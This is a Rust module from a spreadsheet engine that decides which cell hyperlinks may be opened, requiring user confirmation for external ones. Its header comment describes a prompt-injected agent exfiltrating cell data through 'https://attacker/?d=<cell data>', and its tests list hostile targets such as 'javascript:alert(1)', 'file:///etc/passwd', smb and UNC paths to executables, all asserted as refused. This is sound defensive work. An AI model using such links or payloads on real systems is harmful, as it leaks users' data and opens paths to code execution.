//! Which hyperlink targets may be opened. A cell's link comes from the document (often a file
//! somebody sent), so it is hostile input: only `http`, `https` and `mailto` addresses and, as
//! Excel opens linked files, documents on this computer ([`LOCAL_DOCUMENTS`]: PDF, pictures, text
//! and office files) ever leave the workbook for the system. Programs, scripts, shortcuts and any
//! other file type, network paths in every spelling, `smb:`, custom URL handlers, `javascript:`
//! and the like are refused. A relative file path (`Receipts\a.pdf`, as the TargetMode="External"
//! relationship of an xlsx hyperlink stores it, ECMA-376 Part 1, 18.3.1.47) resolves against the
//! folder of the workbook ([`classify_in`]). Everything else without a scheme stays an in-workbook
//! reference.
//!
//! Opening an allowed address also needs the user's say-so (#2181): `link.open` is reachable by
//! the control channel, the CLI, MCP and workbook scripts, so a prompt-injected agent could open
//! `https://attacker/?d=<cell data>`. Under the default [`LinkPolicy::Confirm`] the command refuses
//! external addresses; only the host, after showing the address and getting OK from the user,
//! opens one through [`crate::Session::open_confirmed_link`], which no command reaches.

use gridcraft_core::{CellRef, RangeRef};
use gridcraft_formula::Expr;
use gridcraft_model::{Hyperlink, Workbook};
use serde_json::{Value as Json, json};

use crate::{EngineError, Result, Session, UiRequest};

/// Whether `link.open` may hand an external (`http`/`https`/`mailto`) address to the host without
/// asking. Set by the host in code, never by a command, so a programmatic caller can't widen it.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum LinkPolicy {
    /// `link.open` refuses external addresses; the user opens them by clicking the link, which
    /// asks first ([`Session::open_confirmed_link`]). References still navigate.
    #[default]
    Confirm,
    /// The host trusts every caller of this session (an embedding that vets requests itself):
    /// `link.open` opens allowed addresses directly. Disallowed schemes stay refused.
    Allow,
}

/// The error a programmatic `link.open` of a web or e-mail address returns.
pub const NEEDS_CONFIRMATION: &str = "Web, e-mail and file links open only when the user clicks them and confirms; a command can't open them.";

impl Session {
    /// Opens a link the user has just confirmed in the host's "Open Hyperlink" prompt: an allowed
    /// address or a local document goes to the host (`UiRequest::OpenUrl`, a document as a
    /// `file://` URL), a reference selects, anything else is refused ([`Session::classify_link`]).
    /// Not a command: only host code that showed the user this exact address may call it.
    pub fn open_confirmed_link(&mut self, target: &str) -> Result<Json> {
        match self.classify_link(target) {
            LinkKind::Internal(r) => self.execute("edit.goTo", json!({"reference": r.trim_start_matches('#')})),
            LinkKind::External(u) => {
                self.ui_requests.push(UiRequest::OpenUrl(u.clone()));
                Ok(json!({"opened": u}))
            }
            LinkKind::LocalFile(p) => {
                self.ui_requests.push(UiRequest::OpenUrl(file_url(&p)));
                Ok(json!({"opened": p}))
            }
            LinkKind::Refused(why) => Err(EngineError::Other(why)),
        }
    }

    /// [`classify_in`] for a link of the active workbook: a defined name or table of it stays a
    /// reference even when it looks like a file name (`Tax.Rate`), and relative file paths resolve
    /// against the workbook's folder.
    pub fn classify_link(&self, target: &str) -> LinkKind {
        let Some(d) = self.active() else { return classify_in(target, None) };
        let t = target.trim();
        if !t.is_empty() && (d.wb.name(t, d.wb.active_sheet()).is_some() || d.wb.table(t).is_some()) {
            return LinkKind::Internal(t.to_string());
        }
        classify_in(target, d.path.as_deref())
    }
}

/// What a link target is.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum LinkKind {
    /// A cell, range, name or table of the workbook (`Sheet2!A1`, `Total`).
    Internal(String),
    /// An address to hand to the system, trimmed: `http`, `https` or `mailto` only.
    External(String),
    /// Refused, with the reason to show.
    Refused(String),
    /// A document on this computer ([`is_local_document`]): its absolute path, percent-decoded.
    LocalFile(String),
}

/// The file types a link may open on this computer, in the program the system uses for them.
pub const LOCAL_DOCUMENTS: [&str; 20] = [
    "pdf", "png", "jpg", "jpeg", "gif", "bmp", "tif", "tiff", "webp", "txt", "csv", "xlsx", "xls", "ods", "docx", "doc", "odt", "pptx", "odp", "rtf",
];

const CONTROL: &str = "The link contains control characters.";
const NETWORK: &str = "Links to network locations aren't opened.";
const UNSAVED: &str = "This link is relative to the workbook's folder: save the workbook first.";

/// Like [`classify`], and a link to a document on this computer is a [`LinkKind::LocalFile`]: an
/// absolute path (`C:\Docs\a.pdf`, `/home/me/a.pdf`), a `file:` URL without a host, or a path
/// relative to the folder of `workbook_path`. With no workbook path (unsaved) or a workbook on a
/// network share, a relative path is refused. Never panics.
pub fn classify_in(target: &str, workbook_path: Option<&str>) -> LinkKind {
    let t = target.trim();
    if t.chars().any(char::is_control) {
        return LinkKind::Refused(CONTROL.into());
    }
    if let Some(rest) = t.get(..5).filter(|p| p.eq_ignore_ascii_case("file:")).and_then(|_| t.get(5..)) {
        return file_link(rest);
    }
    if is_drive_path(t) {
        return local(percent_decode(t));
    }
    let base = classify(t);
    if !matches!(base, LinkKind::Internal(_)) || t.starts_with('#') || RangeRef::parse(t).is_some() {
        return base;
    }
    let decoded = percent_decode(t);
    if !looks_like_file(&decoded) {
        return base;
    }
    if decoded.chars().any(char::is_control) {
        return LinkKind::Refused(CONTROL.into());
    }
    if is_network(&decoded) {
        return LinkKind::Refused(NETWORK.into());
    }
    if is_absolute(&decoded) {
        return local(decoded);
    }
    let Some(book) = workbook_path else { return LinkKind::Refused(UNSAVED.into()) };
    if is_network(book) {
        return LinkKind::Refused(NETWORK.into());
    }
    let Some(folder) = book.rfind(['/', '\\']).and_then(|i| book.get(..=i)) else { return LinkKind::Refused(UNSAVED.into()) };
    let relative = if folder.ends_with('/') { decoded.replace('\\', "/") } else { decoded };
    local(format!("{folder}{relative}"))
}

/// Whether `path` is an absolute path on this computer (not a network location) to a document
/// type in [`LOCAL_DOCUMENTS`] (case-insensitive).
pub fn is_local_document(path: &str) -> bool {
    if path.chars().any(char::is_control) || is_network(path) || !is_absolute(path) {
        return false;
    }
    // No `:` past a drive letter: `a.exe:x.pdf` names a stream of `a.exe` on Windows.
    let body = if is_drive_path(path) { path.get(2..).unwrap_or_default() } else { path };
    if body.contains(':') {
        return false;
    }
    let name = body.rsplit(['/', '\\']).next().unwrap_or_default();
    name.rsplit_once('.').is_some_and(|(_, ext)| LOCAL_DOCUMENTS.iter().any(|d| d.eq_ignore_ascii_case(ext)))
}

/// The `file://` URL the system opener gets for a local document's path; [`classify_in`] reads it
/// back as the same [`LinkKind::LocalFile`].
pub fn file_url(path: &str) -> String {
    let p = path.replace('\\', "/");
    let mut out = String::from("file://");
    if !p.starts_with('/') {
        out.push('/');
    }
    for b in p.bytes() {
        if b.is_ascii_alphanumeric() || b"/:-._~".contains(&b) {
            out.push(char::from(b));
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

/// The part of a `file:` URL after the scheme: only a local (empty or `localhost`) host.
fn file_link(rest: &str) -> LinkKind {
    let path = match rest.strip_prefix("//") {
        Some(after) => {
            let (host, path) = after.find('/').and_then(|i| Some((after.get(..i)?, after.get(i..)?))).unwrap_or((after, ""));
            if !host.is_empty() && !host.eq_ignore_ascii_case("localhost") {
                return LinkKind::Refused(NETWORK.into());
            }
            path
        }
        None => rest,
    };
    let decoded = percent_decode(path);
    if decoded.chars().any(char::is_control) {
        return LinkKind::Refused(CONTROL.into());
    }
    // `file:///C:/a.pdf` is the path `C:/a.pdf`.
    let decoded = match decoded.strip_prefix('/') {
        Some(p) if is_drive_path(p) => p.to_string(),
        _ => decoded,
    };
    local(decoded)
}

/// A resolved path: a document is opened, anything else is refused.
fn local(path: String) -> LinkKind {
    if path.chars().any(char::is_control) {
        return LinkKind::Refused(CONTROL.into());
    }
    if is_network(&path) {
        return LinkKind::Refused(NETWORK.into());
    }
    if is_local_document(&path) {
        LinkKind::LocalFile(path)
    } else {
        LinkKind::Refused("Only documents on this computer (PDF, pictures, text and office files) are opened, never programs or other files.".into())
    }
}

/// `C:\…` or `C:/…`.
fn is_drive_path(p: &str) -> bool {
    let b = p.as_bytes();
    matches!(b, [letter, b':', b'/' | b'\\', ..] if letter.is_ascii_alphabetic())
}

fn is_absolute(p: &str) -> bool {
    p.starts_with('/') || is_drive_path(p)
}

/// A network location in any spelling of its leading separators (`\\host`, `//host`, `/\host`).
fn is_network(p: &str) -> bool {
    let mut lead = p.chars().take(2);
    matches!((lead.next(), lead.next()), (Some('/' | '\\'), Some('/' | '\\')))
}

/// A schemeless target that names a file rather than a place in the workbook: it has a folder
/// separator or ends in an extension (`calc.exe`, `a.pdf`).
fn looks_like_file(t: &str) -> bool {
    t.contains(['/', '\\'])
        || t.rsplit_once('.')
            .is_some_and(|(stem, ext)| !stem.is_empty() && (1..=5).contains(&ext.len()) && ext.chars().all(|c| c.is_ascii_alphanumeric()))
}

/// `%XX` escapes decoded; a malformed escape stays as it is.
fn percent_decode(s: &str) -> String {
    if !s.contains('%') {
        return s.to_string();
    }
    let hex = |c: u8| char::from(c).to_digit(16).and_then(|v| u8::try_from(v).ok());
    let mut out = Vec::with_capacity(s.len());
    let mut it = s.bytes();
    while let Some(c) = it.next() {
        if c == b'%' {
            let mut look = it.clone();
            if let (Some(h), Some(l)) = (look.next().and_then(hex), look.next().and_then(hex)) {
                out.push(h * 16 + l);
                it = look;
                continue;
            }
        }
        out.push(c);
    }
    String::from_utf8_lossy(&out).into_owned()
}

const ALLOWED: [&str; 3] = ["http", "https", "mailto"];

/// Classifies a link target without ever opening a local file (print and PDF export use it): only
/// http, https and mailto leave the workbook. Never panics.
pub fn classify(target: &str) -> LinkKind {
    let t = target.trim();
    if t.chars().any(char::is_control) {
        return LinkKind::Refused("The link contains control characters.".into());
    }
    if t.starts_with("\\\\") || t.starts_with("//") {
        return LinkKind::Refused("Links to network locations aren't opened.".into());
    }
    if RangeRef::parse(t).is_some() {
        return LinkKind::Internal(t.to_string());
    }
    let Some((scheme, rest)) = t.split_once(':') else { return LinkKind::Internal(t.to_string()) };
    let scheme_like = scheme.chars().next().is_some_and(|c| c.is_ascii_alphabetic())
        && scheme.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'));
    if !scheme_like {
        return LinkKind::Internal(t.to_string());
    }
    let lower = scheme.to_ascii_lowercase();
    if ALLOWED.contains(&lower.as_str()) && !rest.trim().is_empty() {
        LinkKind::External(t.to_string())
    } else {
        LinkKind::Refused(format!("Links of type \"{lower}:\" aren't opened. Only http, https and mailto links are allowed."))
    }
}

/// The link of a cell: the one stored with it, or, for a cell whose formula is `HYPERLINK(target, …)`,
/// the target that formula currently evaluates to. A scheme-less web address (`google.com`) is
/// opened over `https`, as Excel does.
pub fn cell_link(wb: &Workbook, sheet: usize, at: CellRef) -> Option<Hyperlink> {
    let sh = wb.sheet(sheet)?;
    if let Some(h) = sh.hyperlinks.get(&at) {
        return Some(h.clone());
    }
    let expr = sh.cell(at)?.formula.as_ref()?.expr()?;
    let Expr::Call(name, args) = &expr else { return None };
    if name != "HYPERLINK" {
        return None;
    }
    let value = gridcraft_calc::evaluate_expr(wb, sheet, at, args.first()?);
    let target = value.display().trim().to_string();
    if target.is_empty() || matches!(value, gridcraft_core::Value::Error(_)) {
        return None;
    }
    // a defined name or a table of that spelling (`sales.data`) stays an internal target
    let internal_name = wb.name(&target, sheet).is_some() || wb.table(&target).is_some();
    let target = if looks_like_web_address(&target) && !internal_name { format!("https://{target}") } else { target };
    let external = !matches!(classify(&target), LinkKind::Internal(_));
    Some(Hyperlink { target, tooltip: None, external, display: None })
}

fn looks_like_web_address(t: &str) -> bool {
    if t.contains(|c: char| c.is_whitespace() || matches!(c, '\\' | '!')) {
        return false;
    }
    // the host ends at the path, query or fragment (`google.com/x`, `google.com?q=1`, `google.com#top`)
    let host = t.split(['/', '?', '#']).next().unwrap_or(t);
    // with an optional port (`example.com:8443`); any other colon is a scheme or a sheet reference
    let host = match host.split_once(':') {
        Some((h, port)) if !port.is_empty() && port.len() <= 5 && port.bytes().all(|b| b.is_ascii_digit()) => h,
        Some(_) => return false,
        None => host,
    };
    let Some((_, tld)) = host.rsplit_once('.') else { return false };
    tld.len() >= 2
        && tld.chars().all(|c| c.is_ascii_alphabetic())
        && !["xlsx", "xlsm", "xlsb", "xls", "csv", "txt", "pdf", "doc", "docx"].contains(&tld.to_ascii_lowercase().as_str())
        && RangeRef::parse(t).is_none()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_http_https_and_mailto_leave_the_workbook() {
        for ok in ["http://a.example/x", "HTTPS://A.example", "  https://a.example  ", "MailTo:a@b.example"] {
            assert!(matches!(classify(ok), LinkKind::External(_)), "{ok}");
        }
        assert_eq!(classify(" https://a.example "), LinkKind::External("https://a.example".into()));
        for bad in [
            "javascript:alert(1)",
            "JaVaScRiPt:alert(1)",
            "file:///etc/passwd",
            "smb://host/share",
            "ms-excel:ofe|u|http://x",
            "\\\\host\\share\\x.exe",
            "//host/share",
            "C:\\Windows\\calc.exe",
            "\tjavascript:1",
            "java\nscript:1",
            "\u{1}http://a.example",
            "http:",
            "mailto:",
            "x-custom://a",
        ] {
            assert!(matches!(classify(bad), LinkKind::Refused(_)), "{bad:?} -> {:?}", classify(bad));
        }
    }

    #[test]
    fn references_stay_internal() {
        for r in ["Sheet2!A1", "'My Sheet'!B2:C3", "A1:B2", "#Sheet1!A1", "Total", "", "   "] {
            assert!(matches!(classify(r), LinkKind::Internal(_)), "{r:?} -> {:?}", classify(r));
        }
    }

    #[test]
    fn file_urls_read_back_as_the_same_document() {
        for p in ["/home/me/a b#1%.pdf", "C:\\Docs\\Ünï.xlsx"] {
            let LinkKind::LocalFile(back) = classify_in(&file_url(p), None) else { panic!("{p}") };
            assert_eq!(back.replace('\\', "/"), p.replace('\\', "/"));
        }
        assert!(matches!(classify_in("C:\\a.exe:x.pdf", None), LinkKind::Refused(_)));
    }

    /// A command can't open a local document; the user's confirmed click opens it, relative to
    /// the workbook's folder, and a defined name that looks like a file name still navigates.
    #[test]
    fn local_documents_open_only_after_confirmation() {
        let mut s = Session::default();
        s.new_workbook();
        s.execute("formulas.defineName", json!({"name": "Tax.Rate", "refersTo": "=Sheet1!$B$2"})).unwrap();
        if let Ok(d) = s.doc_mut() {
            d.path = Some("/home/me/Finance/book.xlsx".into());
        }
        let e = s.execute("link.open", json!({"url": "Receipts/a.pdf"})).unwrap_err().to_string();
        assert!(e.contains(NEEDS_CONFIRMATION), "{e}");
        assert!(s.take_ui_requests().is_empty());
        assert_eq!(s.open_confirmed_link("Receipts/a.pdf").unwrap(), json!({"opened": "/home/me/Finance/Receipts/a.pdf"}));
        assert_eq!(s.take_ui_requests(), vec![UiRequest::OpenUrl("file:///home/me/Finance/Receipts/a.pdf".into())]);
        assert!(s.open_confirmed_link("Receipts/calc.exe").is_err());
        assert!(matches!(s.classify_link("Tax.Rate"), LinkKind::Internal(_)));
        assert!(matches!(classify_in("Tax.Rate", None), LinkKind::Refused(_)), "without the workbook it reads as a file");
    }
}
